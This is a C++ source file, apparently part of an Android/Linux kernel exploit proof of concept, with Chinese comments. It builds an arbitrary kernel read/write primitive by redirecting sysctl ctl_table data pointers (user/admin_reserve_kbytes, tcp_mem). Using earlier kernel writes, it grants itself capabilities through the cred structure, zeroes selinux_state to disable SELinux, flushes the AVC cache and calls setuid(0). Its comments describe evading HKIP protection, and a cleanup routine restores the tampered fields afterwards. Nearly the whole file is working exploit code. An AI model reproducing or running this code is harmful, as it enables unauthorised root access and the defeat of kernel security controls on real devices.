#include "prim2.h"
#include <cstring>
#include "../tools.h"
#include "fcntl.h"
#include "../const.h"
#include "../selinux/const.h"
#include <sys/socket.h>
#include <netinet/in.h>
#include <fstream>
#include <unistd.h>
#include <asm-generic/unistd.h>
using std::cout, std::hex, std::dec, std::string, std::ifstream;
void Prim2::read_rt(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, bool quiet) {
    Print print("原语2");
    std::lock_guard lg(rw_mtx);
    //相比Prim类，此原语不耗槽、无寄生写，所以无需保存上次读的地址节约槽（反而增加代码复杂度）
    print.dbg("read_rt: addr=", ultohex(addr, true), " qwords=", n);
    write_rt_nolock(LINK_TCPMEM_DATA+slide, addr, print, true);
    data = get_api(n);
    if (!quiet && !data.empty()) {
        print.dbg("read_rt 完成: data[0]=", ultohex(data[0], true));
    }
}

void Prim2::write_rt(unsigned long addr, unsigned long val, bool quiet) {
    Print print("原语2");
    std::lock_guard lg(rw_mtx);
    write_rt_nolock(addr, val, print, quiet);
}

Prim2::Prim2() {
    Print print("原语2");
    //HKIP不检查进程CAP_SETGID/SETUID，且通过系统调用修改自己的gid和uid会加入白名单，不杀
    //val寄生写落在+0x7e0，槽区结束点在+0x7b0 (如有更改见const.h)，真符号在+0x7f8，安全
    //val低位是0xe0，即0b1110'0000，bit6/7对应CAP_SETGID/SETUID
    if (parent_task_cred == 0) {
        print.err("尚未定位当前进程 cred 指针 (parent_task_cred == 0)，无法构造原语2");
        exit(1);
    }
    const unsigned long cap_payload = LINK_LOCK_START + 0xFE0 + slide;
    print("临时放宽进程 CAP 权限 (写入 cred+0x38 @ ", ultohex(parent_task_cred + 0x38, true), ")");
    write_1_rt(parent_task_cred + 0x38, cap_payload);

    std::vector<unsigned long> data;
    Prim::getInstance().read_rt(LINK_SELINUX_STATE + slide, data, 104/8, 0);
    unsigned long prot_bak = data[1];
    unsigned long avc_ptr = data[12];
    print("已备份 selinux_state: prot=", ultohex(prot_bak, true), ", avc=", ultohex(avc_ptr, true));
    //寄生写落bool checkreqprot，把原本的false变成true。用零写修复。
    Prim::getInstance().write_rt(LINK_SELINUX_STATE + slide, 0, 2);
    print("建立 user_reserve_kbytes.data 自指，并临时将 AVC 缓存上限由 512 降至 0");
    //踩maxlen和mode，实测构造时无影响，构造完成后修复
    Prim::getInstance().write_rt(LINK_UserReserveKbytes_DATA + slide, LINK_UserReserveKbytes_DATA + slide, 1);
    Prim::getInstance().write_rt(avc_ptr, 0, 2);

    print.warn("即将临时置零 selinux_state.prot 以放行 setuid(0)；恢复前短时卡顿或刷 WARN 属正常（异常通常自动重启，仅持续卡死时再长按「音量下+电源键」强启）");
    //最终内核会判断SELinux未初始化->全局allow
    Prim::getInstance().write_rt(LINK_SELINUX_STATE + 8 + slide, 0, 2);
    clear_avc();
    //用syscall，不要走POSIX，不然会改子线程
    if (syscall(__NR_setuid, 0) < 0 || geteuid() != 0) {
        print.err("setuid(0) 失败或 euid 未生效: errno=", strerror(errno), " euid=", geteuid());
        exit(1);
    }
    if (syscall(__NR_setgid, 0) < 0 || getgid() != 0) {
        print.err("setgid(0) 失败或 gid 未生效: errno=", strerror(errno), " gid=", getgid());
        exit(1);
    }
    print("已切换进程凭据: uid=", getuid(), " euid=", geteuid(), " gid=", getgid(), " egid=", getegid());
    //此时需要prot = 0、已清avc (SELinux失效) + uid = 0 (过open/write检查)
    fd_user = open(PATH_USER, O_WRONLY);
    if (fd_user < 0) {
        print.err("打开 ", PATH_USER, " 失败: ", strerror(errno));
        exit(1);
    }
    fd_admin = open(PATH_ADMIN, O_WRONLY);
    if (fd_admin < 0) {
        print.err("打开 ", PATH_ADMIN, " 失败: ", strerror(errno));
        exit(1);
    }
    {
        auto s = ultohex(LINK_AdminReserveKbytes_DATA + slide, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_user,
        s.c_str(), s.size(), 0);
        if (rc < 0) {
            print.err("pwrite 建立 user.data -> admin.data 失败: ", strerror(errno));
            exit(1);
        }
    }
    //此时已构造完成，可调用成员函数
    write_rt(LINK_SELINUX_STATE+8+slide, prot_bak, true);
    print("已打通零寄生写通道 (user.data -> admin.data) 并恢复 prot=", ultohex(prot_bak, true), "，屏幕响应应恢复正常");
    //顺便设权为0666，注意内核帮我们转成小端
    write_rt(LINK_UserReserveKbytes_DATA+8+slide, 0x000001b6'00000008, true);
    write_rt(LINK_AdminReserveKbytes_DATA+8+slide, 0x000001b6'00000008, true);
    //这是恰好512：0x00000000'00000200，写进去的是字符串，内核转小端 = 0x00200000'00000000，低4字节正好是512
    write_rt(avc_ptr, 512, true);
    print("已修复 ctl_table 受损字段 (maxlen/mode) 并恢复 avc_cache_threshold=512");
    print("零寄生内核读写原语 (pwrite) 构建完成");
}

Prim2::~Prim2() {
    close(fd_user);
    close(fd_admin);
}

void Prim2::close_leak_fds() {
    if (fd_user >= 0) { close(fd_user); fd_user = -1; }
    if (fd_admin >= 0) { close(fd_admin); fd_admin = -1; }
}

void Prim2::check_addr(unsigned long addr) {
    if (getenv("SKIP_ADDR_GUARD")) return;
    Print print("地址校验");
    if (addr == LINK_UserReserveKbytes_DATA + slide || addr == LINK_AdminReserveKbytes_DATA + slide) {
        print.err("禁止覆盖原语2自身 ctl_table 指针字段: addr=", ultohex(addr, true));
        exit(1);
    }
    if (addr % 8 != 0) {
        print.err("原语2写地址未按 8 字节对齐: addr=", ultohex(addr, true));
        exit(1);
    }
    //Prim::check_addr()同款约束
    const unsigned long data_start = LINK_DATA_START + slide, data_end = LINK_DATA_END + slide;
    auto in = [](unsigned long a, unsigned long n, unsigned long lo, unsigned long hi) {
        return a >= lo && a + n <= hi;
    };
    auto writable = [&](unsigned long a, unsigned long n) {
        return in(a, n, data_start, data_end) ||
               in(a, n, LINK_LINEAR_START, LINK_LINEAR_END);
    };
    if (!writable(addr, 8)) {
        print.err("addr=", ultohex(addr, true), " 超出可写内核数据段/线性映射范围 [",
                  ultohex(data_start, true), ", ", ultohex(data_end, true), ")");
        exit(1);
    }
}

void Prim2::write_rt_nolock(unsigned long addr, unsigned long val, Print &print, bool quiet) {
    if (!quiet) print.dbg("write_rt: addr=", ultohex(addr, true), " val=", ultohex(val, true));
    check_addr(addr);
    {
        auto s = ultohex(addr, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_user, s.c_str(), s.size(), 0);
        if (rc < 0) {
            print.err("pwrite 设置 *admin.data = ", ultohex(addr, true), " 失败: ", strerror(errno));
            exit(1);
        }
    }
    {
        auto s = ultohex(val, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_admin, s.c_str(), s.size(), 0);
        if (rc < 0) {
            print.err("pwrite 写入 *(", ultohex(addr, true), ") = ", ultohex(val, true), " 失败: ", strerror(errno));
            exit(1);
        }
    }
}

void Prim2::clear_avc() {
    Print print("原语2");
    //此时已把avc缓存上限avc.avc_cache_threshold写成0，原值512
    //这样每次插入都触发清缓存，内核一次清16个，至少要清512 / 16 = 32次
    //下面有19+17 = 36次
    static constexpr int SOCK_KEYS[][3] = {
        {AF_UNIX,   SOCK_STREAM,     0},
        {AF_UNIX,   SOCK_DGRAM,      0},
        {AF_UNIX,   SOCK_SEQPACKET,  0},
        {AF_INET,   SOCK_STREAM,     0},
        {AF_INET,   SOCK_DGRAM,      0},
        {AF_INET,   SOCK_DGRAM,      IPPROTO_ICMP},
        {AF_INET,   SOCK_RAW,        IPPROTO_ICMP},
        {AF_INET,   SOCK_DCCP,       0},
        {AF_INET,   SOCK_STREAM,     IPPROTO_SCTP},
        {AF_INET6,  SOCK_STREAM,     0},
        {AF_INET6,  SOCK_DGRAM,      0},
        {AF_INET6,  SOCK_DGRAM,      IPPROTO_ICMPV6},
        {AF_PACKET, SOCK_RAW,        0},
        {AF_PPPOX,  SOCK_DGRAM,      1},
        {AF_VSOCK,  SOCK_STREAM,     0},
        {AF_ALG,    SOCK_SEQPACKET,  0},
        {AF_NFC,    SOCK_STREAM,     0},
        {AF_TIPC,   SOCK_RDM,        0},
        {AF_KCM,    SOCK_SEQPACKET,  0},
    };
    static constexpr int NL_PROTOS[] = {0, 1, 4, 5, 6, 7, 8, 9, 10, 11, 12, 14, 15, 16, 18, 20, 21};
    auto read_hash_stats = []() {
        string line[3];
        ifstream ifs("/sys/fs/selinux/avc/hash_stats");
        for (auto &e : line) {
            if (!getline(ifs, e)) e = "?";
        }
        return line[0] + " | " + line[1] + " | " + line[2];
    };
    print("AVC 缓存清理前: [", read_hash_stats(), "]");
    for (auto &e: SOCK_KEYS) {
        auto fd = socket(e[0], e[1], e[2]);
        if (fd > 0) close(fd);
    }
    for (auto &e: NL_PROTOS) {
        auto fd = socket(AF_NETLINK, SOCK_RAW, e);
        if (fd > 0) close(fd);
    }
    print("AVC 缓存清理后: [", read_hash_stats(), "] (条目数显著下降说明清理成功)");
}


// ===== 收尾还原（默认在 POC 第 8 步、exec --verify 之前调用；XYAO_KEEP_LEAK=1 时跳过） =====
// 原值读自 assets/boot251/vmlinux.elf（链接地址；运行时 +0x80000 + slide）。
// 结果：user/admin 两个 ctl_table 完全恢复原样；tcp_mem 的 data 指针最后停在 A（admin data 字段）。
// —— 由 user.data→admin.data 互指结构决定（状态搜索说没有「全恢复」的 pwrite 序列）；
//    此时 tcp_mem 仍 0644、maxlen=24 → 只是读会显示 6 个 u32（含内核指针）；写已不可为。
void Prim2::cleanup_leak() {
    Print print("通道清理");
    const unsigned long SH = slide + 0x80000UL;   // SHIFT_ALL 的固定 misalignment
    const unsigned long U  = LINK_UserReserveKbytes_DATA + slide; // user ctl_table 的 .data 字段地址
    const unsigned long A  = LINK_AdminReserveKbytes_DATA + slide;
    const unsigned long T  = LINK_TCPMEM_DATA + slide;
    const unsigned long Pu = 0xffffffc012f859e0UL + SH;  // 原 user_reserve_kbytes 变量
    const unsigned long Pa = 0xffffffc012f859e8UL + SH;  // 原 admin_reserve_kbytes 变量
    constexpr unsigned long MODE_644 = 0x1a4UL << 32;    // mode 在 qword 的高 32 位

    auto pw = [&](int fd, unsigned long v) -> bool {
        std::string s = ultohex(v, true);
        ssize_t rc = pwrite(fd, s.data(), s.size(), 0);
        if (rc < 0) { print.err("清理 pwrite fd=", fd, " 失败: ", strerror(errno)); return false; }
        return true;
    };

    print("正在还原临时内核写通道 (恢复 sysctl 权限 0644、长度与原始指针)...");
    write_rt(U + 8, 8UL | MODE_644, true);
    write_rt(A + 8, 8UL | MODE_644, true);
    write_rt(T + 8, 24UL | MODE_644, true);

    int fd_tcp = open("/proc/sys/net/ipv4/tcp_mem", O_WRONLY);
    if (fd_tcp < 0) { print.err("打开 tcp_mem 失败: ", strerror(errno)); return; }

    // pwrite 序列（状态搜索求得的 5 步；u=user.data 字段, a=admin.data 字段, t=tcp_mem.data 字段）
    pw(fd_user, U);   // a := U
    pw(fd_admin, T);  // u := T
    pw(fd_user, A);   // t := A
    pw(fd_admin, Pu); // u := Pu  → user_reserve 恢复
    pw(fd_tcp, Pa);   // a := Pa  → admin_reserve 恢复

    // 两个 sysctl 的值也写回默认值（原值 131072 / 8192）
    pw(fd_user, 0x20000UL);
    pw(fd_admin, 0x2000UL);
    close(fd_tcp);
    print("清理完成: user_reserve_kbytes=131072 (0644), admin_reserve_kbytes=8192 (0644); tcp_mem 仅留只读指向 (0644 不可写)");
}
